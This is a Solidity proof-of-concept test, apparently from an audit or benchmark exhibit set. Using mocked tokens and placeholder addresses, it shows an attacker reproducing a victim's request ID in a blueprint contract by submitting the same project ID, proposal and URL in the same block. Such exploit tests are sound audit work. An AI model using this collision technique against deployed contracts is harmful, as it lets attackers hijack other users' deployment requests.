// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures a real payment token and non-zero costs.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("same-project-id");
        string memory proposal = "base64Proposal";
        string memory serverURL = "serverURL";

        // Both calls execute at the same block.timestamp in this test.
        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);

        vm.prank(attacker);
        bool ok;
        bytes32 attackerReq;
        try blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL) returns (bytes32 r) {
            ok = true;
            attackerReq = r;
        } catch {
            ok = false;
        }

        // Harmful outcome: identical projectId/proposal/URL in the same block
        // must produce a colliding requestID controlled by the attacker.
        assertTrue(ok, "attacker call reverted: same-project collision impossible");
        assertEq(attackerReq, victimReq, "requestIDs differ: sender/projectId mixed into derivation");
    }
}
